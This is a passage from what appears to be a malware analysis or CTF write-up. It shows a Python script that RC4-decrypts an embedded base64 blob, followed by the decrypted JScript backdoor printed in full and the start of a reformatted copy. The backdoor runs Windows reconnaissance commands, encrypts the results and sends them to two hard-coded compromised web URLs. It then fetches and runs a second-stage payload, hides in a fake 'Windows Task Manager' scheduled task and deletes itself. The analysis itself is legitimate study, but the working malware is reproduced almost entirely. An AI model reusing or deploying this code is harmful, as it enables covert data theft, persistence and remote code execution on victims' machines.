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"

rc4 = RC4Encryption(b'EzZETcSXyKAdF_e5I2i1')
rc4.make_key()
cipher = rc4.encrypt(b64decode(payload))

print(cipher.decode())
```

```
┌──(kali㉿kali)-[~/Downloads]
└─$ python get_payload2.py

RC4Encryption  Copyright (C) 2021, 2024  Maurice Lambert
This program comes with ABSOLUTELY NO WARRANTY.
This is free software, and you are welcome to redistribute it
under certain conditions.

function UspD(zDmy)
{var m3mH = WScript.CreateObject("ADODB.Stream")
m3mH.Type = 2;m3mH.CharSet = '437';m3mH.Open();m3mH.LoadFromFile(zDmy);var c0xi = m3mH.ReadText;m3mH.Close();return cz_b(c0xi);}var CKpR = new Array ("http://www.saipadiesel124.com/wp-content/plugins/imsanity/tmp.php","http://www.folk-cantabria.com/wp-content/plugins/wp-statistics/includes/classes/gallery_create_page_field.php");var tpO8 = "w3LxnRSbJcqf8HrU";var auME = new Array("systeminfo > ","net view >> ","net view /domain >> ","tasklist /v >> ","gpresult /z >> ","netstat -nao >> ","ipconfig /all >> ","arp -a >> ","net share >> ","net use >> ","net user >> ","net user administrator >> ","net user /domain >> ","net user administrator /domain >> ","set  >> ","dir %systemdrive%\x5cUsers\x5c*.* >> ","dir %userprofile%\x5cAppData\x5cRoaming\x5cMicrosoft\x5cWindows\x5cRecent\x5c*.* >> ","dir %userprofile%\x5cDesktop\x5c*.* >> ","tasklist /fi \x22modules eq wow64.dll\x22  >> ","tasklist /fi \x22modules ne wow64.dll\x22 >> ","dir \x22%programfiles(x86)%\x22 >> ","dir \x22%programfiles%\x22 >> ","dir %appdata% >>");var QUjy = new ActiveXObject("Scripting.FileSystemObject");var LIxF = WScript.ScriptName;var w5mY = "";var ruGx = TfOh();function hLit(XngP,y1qa)
{char_set = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";var Rj3c = "";var OKpB = "";for (var i = 0; i < XngP.length; ++i)
{var B8wU = XngP.charCodeAt(i);var LUxg = B8wU.toString(2);while (LUxg.length < (y1qa ? 8 : 16))
LUxg = "0" + LUxg;OKpB += LUxg;while (OKpB.length >= 6)
{var vjUu = OKpB.slice(0,6);OKpB = OKpB.slice(6);Rj3c += this.char_set.charAt(parseInt(vjUu,2));}}if (OKpB)
{while (OKpB.length < 6) OKpB += "0";Rj3c += this.char_set.charAt(parseInt(OKpB,2));}while (Rj3c.length % (y1qa ? 4 : 8) != 0)
Rj3c += "=";return Rj3c;}var b92A = [];b92A['C7']   = '80';b92A['FC']   = '81';b92A['E9']   = '82';b92A['E2']   = '83';b92A['E4']   = '84';b92A['E0']   = '85';b92A['E5']   = '86';b92A['E7']   = '87';b92A['EA']   = '88';b92A['EB']   = '89';b92A['E8']   = '8A';b92A['EF']   = '8B';b92A['EE']   = '8C';b92A['EC']   = '8D';b92A['C4']   = '8E';b92A['C5']   = '8F';b92A['C9']   = '90';b92A['E6']   = '91';b92A['C6']   = '92';b92A['F4']   = '93';b92A['F6']   = '94';b92A['F2']   = '95';b92A['FB']   = '96';b92A['F9']   = '97';b92A['FF']   = '98';b92A['D6']   = '99';b92A['DC']   = '9A';b92A['A2']   = '9B';b92A['A3']   = '9C';b92A['A5']   = '9D';b92A['20A7'] = '9E';b92A['192']  = '9F';b92A['E1']   = 'A0';b92A['ED']   = 'A1';b92A['F3']   = 'A2';b92A['FA']   = 'A3';b92A['F1']   = 'A4';b92A['D1']   = 'A5';b92A['AA']   = 'A6';b92A['BA']   = 'A7';b92A['BF']   = 'A8';b92A['2310'] = 'A9';b92A['AC']   = 'AA';b92A['BD']   = 'AB';b92A['BC']   = 'AC';b92A['A1']   = 'AD';b92A['AB']   = 'AE';b92A['BB']   = 'AF';b92A['2591'] = 'B0';b92A['2592'] = 'B1';b92A['2593'] = 'B2';b92A['2502'] = 'B3';b92A['2524'] = 'B4';b92A['2561'] = 'B5';b92A['2562'] = 'B6';b92A['2556'] = 'B7';b92A['2555'] = 'B8';b92A['2563'] = 'B9';b92A['2551'] = 'BA';b92A['2557'] = 'BB';b92A['255D'] = 'BC';b92A['255C'] = 'BD';b92A['255B'] = 'BE';b92A['2510'] = 'BF';b92A['2514'] = 'C0';b92A['2534'] = 'C1';b92A['252C'] = 'C2';b92A['251C'] = 'C3';b92A['2500'] = 'C4';b92A['253C'] = 'C5';b92A['255E'] = 'C6';b92A['255F'] = 'C7';b92A['255A'] = 'C8';b92A['2554'] = 'C9';b92A['2569'] = 'CA';b92A['2566'] = 'CB';b92A['2560'] = 'CC';b92A['2550'] = 'CD';b92A['256C'] = 'CE';b92A['2567'] = 'CF';b92A['2568'] = 'D0';b92A['2564'] = 'D1';b92A['2565'] = 'D2';b92A['2559'] = 'D3';b92A['2558'] = 'D4';b92A['2552'] = 'D5';b92A['2553'] = 'D6';b92A['256B'] = 'D7';b92A['256A'] = 'D8';b92A['2518'] = 'D9';b92A['250C'] = 'DA';b92A['2588'] = 'DB';b92A['2584'] = 'DC';b92A['258C'] = 'DD';b92A['2590'] = 'DE';b92A['2580'] = 'DF';b92A['3B1']  = 'E0';b92A['DF']   = 'E1';b92A['393']  = 'E2';b92A['3C0']  = 'E3';b92A['3A3']  = 'E4';b92A['3C3']  = 'E5';b92A['B5']   = 'E6';b92A['3C4']  = 'E7';b92A['3A6']  = 'E8';b92A['398']  = 'E9';b92A['3A9']  = 'EA';b92A['3B4']  = 'EB';b92A['221E'] = 'EC';b92A['3C6']  = 'ED';b92A['3B5']  = 'EE';b92A['2229'] = 'EF';b92A['2261'] = 'F0';b92A['B1']   = 'F1';b92A['2265'] = 'F2';b92A['2264'] = 'F3';b92A['2320'] = 'F4';b92A['2321'] = 'F5';b92A['F7']   = 'F6';b92A['2248'] = 'F7';b92A['B0']   = 'F8';b92A['2219'] = 'F9';b92A['B7']   = 'FA';b92A['221A'] = 'FB';b92A['207F'] = 'FC';b92A['B2']   = 'FD';b92A['25A0'] = 'FE';b92A['A0']   = 'FF';function TfOh()
{var ayuh = Math.ceil(Math.random()*10 + 25);var name = String.fromCharCode(Math.ceil(Math.random()*24 + 65));var dc9V = WScript.CreateObject("WScript.Network");w5mY = dc9V.UserName;for (var count = 0; count <ayuh ;count++ )
{switch (Math.ceil(Math.random()*3))
  {case 1: 
name = name + Math.ceil(Math.random()*8);      break;    case 2:
        name = name + String.fromCharCode(Math.ceil(Math.random()*24 + 97));      break;    default:
        name = name + String.fromCharCode(Math.ceil(Math.random()*24 + 65));      break;  }}return name;}var wyKN = Blgx(bIdG());try
{var WE86 = bIdG();rGcR();jSm8();}catch(e)
{WScript.Quit();}function jSm8()
{var c9lr = Fv6b();while(true)
{for (var i = 0; i < CKpR.length; i++)
{var Ysyo = CKpR[i];var f3cb = XEWG(Ysyo,c9lr); 
switch (f3cb)
{case "good":
    break;  case "exit": WScript.Quit();    break;  case "work": XBL3(Ysyo);    break;  case "fail": tbMu();    
    break;  default:
    break;}TfOh();}WScript.Sleep((Math.random()*300 + 3600) * 1000);}}function bIdG()
{var spq3= this['\u0041\u0063\u0074i\u0076eX\u004F\u0062j\u0065c\u0074'];var zBVv = new spq3('\u0057\u0053cr\u0069\u0070\u0074\u002E\u0053he\u006C\u006C');return zBVv;}function XBL3(B_TG)
{var YIme =  wyKN + LIxF.substring(0,LIxF.length - 2) + "pif";var Kpxo = new ActiveXObject("MSXML2.XMLHTTP");Kpxo.OPEN("post",B_TG,false);Kpxo.SETREQUESTHEADER("user-agent:","Mozilla/5.0 (Windows NT 6.1; Win64; x64); " + Sz8k());Kpxo.SETREQUESTHEADER("content-type:","application/octet-stream");Kpxo.SETREQUESTHEADER("content-length:","4");Kpxo.SEND("work");if (QUjy.FILEEXISTS(YIme))
{QUjy.DELETEFILE(YIme);}if (Kpxo.STATUS == 200)
{var m3mH = new ActiveXObject("ADODB.STREAM");m3mH.TYPE = 1;m3mH.OPEN();m3mH.WRITE(Kpxo.responseBody);m3mH.Position = 0;m3mH.Type = 2;m3mH.CharSet = "437";var c0xi = m3mH.ReadText(m3mH.Size);var ptF0 = FXx9("2f532d6baec3d0ec7b1f98aed4774843",cz_b(c0xi));NoRS(ptF0,YIme);                      m3mH.Close();}var ruGx = TfOh();c5ae(YIme,B_TG);WScript.Sleep(30000);QUjy.DELETEFILE(YIme);}function tbMu()
{QUjy.DELETEFILE(WScript.SCRIPTFULLNAME);eV_C("TaskManager","Windows Task Manager",w5mY,v_FileName,"EzZETcSXyKAdF_e5I2i1",wyKN,false);KhDn("TaskManager");WScript.Quit();}function XEWG(uXHK,hm2j)
{try
{var Kpxo = new ActiveXObject("MSXML2.XMLHTTP");Kpxo.OPEN("post",uXHK,false);Kpxo.SETREQUESTHEADER("user-agent:","Mozilla/5.0 (Windows NT 6.1; Win64; x64); " + Sz8k());Kpxo.SETREQUESTHEADER("content-type:","application/octet-stream");var rRi3 = hLit(hm2j,true);Kpxo.SETREQUESTHEADER("content-length:",rRi3.length);Kpxo.SEND(rRi3);return Kpxo.responseText;}catch(e)
{return "";}}function Sz8k()
{var n9mV ="";var dc9V = WScript.CreateObject("WScript.Network");var rRi3 = tpO8 + dc9V.ComputerName + w5mY;for (var i = 0; i < 16; i++)
{var YsXA = 0
for (var j = i; j < rRi3.length - 1; j++)
{YsXA = YsXA ^ rRi3.charCodeAt(j);}YsXA =(YsXA % 10);n9mV = n9mV + YsXA.toString(10);}n9mV = n9mV + tpO8;return n9mV;}function rGcR() 
{v_FileName =  wyKN + LIxF.substring(0,LIxF.length - 2) + "js";QUjy.COPYFILE(WScript.ScriptFullName,wyKN + LIxF);var HFp7 = (Math.random()*150 + 350) * 1000;WScript.Sleep(HFp7);eV_C("TaskManager","Windows Task Manager",w5mY,v_FileName,"EzZETcSXyKAdF_e5I2i1",wyKN,true);}function Fv6b()
{var m_Rr =  wyKN + "~dat.tmp";for (var i = 0; i < auME.length; i++)
{WE86.Run("cmd.exe /c " + auME[i] + "\x22" + m_Rr + "\x22",0,true); 
}var nRVN = UspD(m_Rr);WScript.Sleep(1000);QUjy.DELETEFILE(m_Rr);return FXx9("2f532d6baec3d0ec7b1f98aed4774843",nRVN);}function c5ae(YIme,B_TG)
{try
{if (QUjy.FILEEXISTS(YIme))
{WE86.Run("\x22" + YIme + "\x22" );}}catch(e)
{var Kpxo = new ActiveXObject("MSXML2.XMLHTTP");Kpxo.OPEN("post",B_TG,false);var ePMy = "error"; 
Kpxo.SETREQUESTHEADER("user-agent:","Mozilla/5.0 (Windows NT 6.1; Win64; x64); " + Sz8k());Kpxo.SETREQUESTHEADER("content-type:","application/octet-stream");Kpxo.SETREQUESTHEADER("content-length:",ePMy.length);Kpxo.SEND(ePMy);return "";}}function RPbY(r_X5)
{var w8rG="0123456789ABCDEF";var yjrw = w8rG.substr(r_X5 & 15,1);while(r_X5>15)
{r_X5 >>>= 4;yjrw = w8rG.substr(r_X5 & 15,1) + yjrw;}return yjrw;}function NptO(jlEi)
{return parseInt(jlEi,16);}function eV_C(Bjmr,RT6x,O7Ec,YBwP,T9Px,egNr,rmGH)
{try
{var BGfI = WScript.CreateObject("Schedule.Service");BGfI.Connect();var w2cQ = BGfI.GetFolder("WPD");var xSm3 = BGfI.NewTask(0);xSm3.Principal.UserId = O7Ec;xSm3.Principal.LogonType = 6;var wK2F = xSm3.RegistrationInfo;wK2F.Description = RT6x;wK2F.Author = O7Ec;var aYbx = xSm3.Settings;aYbx.Enabled = true;aYbx.StartWhenAvailable = true;aYbx.Hidden = rmGH;var oSP7 = "2015-07-12T11:47:24";var svaG = "2020-03-21T08:00:00";var LDoN = xSm3.Triggers;var r9EC = LDoN.Create(9);r9EC.StartBoundary = oSP7;r9EC.EndBoundary = svaG;r9EC.Id = "LogonTriggerId";r9EC.UserId = O7Ec;r9EC.Enabled = true;var gQu9 = xSm3.Actions.Create(0);gQu9.Path = YBwP;gQu9.Arguments = T9Px;gQu9.WorkingDirectory = egNr;w2cQ.RegisterTaskDefinition(Bjmr,xSm3,6,"","",3);return true;}catch(Err)
{return false;}}function KhDn(Bjmr)
{try
{var UGgw = false;var BGfI = WScript.CreateObject("Schedule.Service");BGfI.Connect()


var w2cQ = BGfI.GetFolder("WPD");var FLs6 = w2cQ.GetTasks(0);if (FLs6.count >= 0) 
{var gk1H = new Enumerator(FLs6);for (; !gk1H.atEnd(); gk1H.moveNext())
{if (gk1H.item().name == Bjmr)
{w2cQ.DeleteTask(Bjmr,0);UGgw = true;}}}}catch(Err)
{return false;}}function cz_b(S3Ws)
{var n9mV = [];var mvAu = S3Ws.length;for (var i = 0; i < mvAu; i++)
{var wtVX = S3Ws.charCodeAt(i);if(wtVX >= 128)
{var h = b92A['' + RPbY(wtVX)];wtVX = NptO(h);}n9mV.push(wtVX);}return n9mV;}function NoRS(ExY2,igeK)
{var m3mH = WScript.CreateObject("ADODB.Stream");m3mH.type = 2;m3mH.Charset = "iso-8859-1";m3mH.Open();m3mH.WriteText(ExY2);m3mH.Flush();m3mH.Position = 0;m3mH.SaveToFile(igeK,2);m3mH.close();}function Blgx(gaWo)
{wyKN = "c:\x5cUsers\x5c" + w5mY + "\x5cAppData\x5cLocal\x5cMicrosoft\x5cWindows\x5c";if (! QUjy.FOLDEREXISTS(wyKN)) 
wyKN = "c:\x5cUsers\x5c" + w5mY + "\x5cAppData\x5cLocal\x5cTemp\x5c";if (! QUjy.FOLDEREXISTS(wyKN)) 
wyKN = "c:\x5cDocuments and Settings\x5c" + w5mY + "\x5cApplication Data\x5cMicrosoft\x5cWindows\x5c";return wyKN
}function FXx9(Z_3F,VMd7)
{var NNSX = [];var JDro = 0;var KagY;var n9mV = '';for (var i = 0; i < 256; i++)
{NNSX[i] = i;}for (var i = 0; i < 256; i++)
{JDro = (JDro + NNSX[i] + Z_3F.charCodeAt(i % Z_3F.length)) % 256;KagY = NNSX[i];NNSX[i] = NNSX[JDro];NNSX[JDro] = KagY;}var i = 0;var JDro = 0;for (var y = 0; y < VMd7.length; y++)
{i = (i + 1) % 256;JDro = (JDro + NNSX[i]) % 256;KagY = NNSX[i];NNSX[i] = NNSX[JDro];NNSX[JDro] = KagY;n9mV += String.fromCharCode(VMd7[y] ^ NNSX[(NNSX[i] + NNSX[JDro]) % 256]);}return n9mV;}
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ 
```

```js
function UspD (zDmy) {
    var m3mH = WScript.CreateObject("ADODB.Stream")
    m3mH.Type = 2;
    m3mH.CharSet = '437';
    m3mH.Open();
    m3mH.LoadFromFile(zDmy);
    var c0xi = m3mH.ReadText;
    m3mH.Close();
    return cz_b(c0xi);
}

var CKpR = new Array("http://www.saipadiesel124.com/wp-content/plugins/imsanity/tmp.php", "http://www.folk-cantabria.com/wp-content/plugins/wp-statistics/includes/classes/gallery_create_page_field.php");
var tpO8 = "w3LxnRSbJcqf8HrU";
var auME = new Array("systeminfo > ", "net view >> ", "net view /domain >> ", "tasklist /v >> ", "gpresult /z >> ", "netstat -nao >> ", "ipconfig /all >> ", "arp -a >> ", "net share >> ", "net use >> ", "net user >> ", "net user administrator >> ", "net user /domain >> ", "net user administrator /domain >> ", "set  >> ", "dir %systemdrive%\x5cUsers\x5c*.* >> ", "dir %userprofile%\x5cAppData\x5cRoaming\x5cMicrosoft\x5cWindows\x5cRecent\x5c*.* >> ", "dir %userprofile%\x5cDesktop\x5c*.* >> ", "tasklist /fi \x22modules eq wow64.dll\x22  >> ", "tasklist /fi \x22modules ne wow64.dll\x22 >> ", "dir \x22%programfiles(x86)%\x22 >> ", "dir \x22%programfiles%\x22 >> ", "dir %appdata% >>");
var QUjy = new ActiveXObject("Scripting.FileSystemObject");
var LIxF = WScript.ScriptName;
var w5mY = "";
var ruGx = TfOh();

function hLit (XngP, y1qa) {
    char_set = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
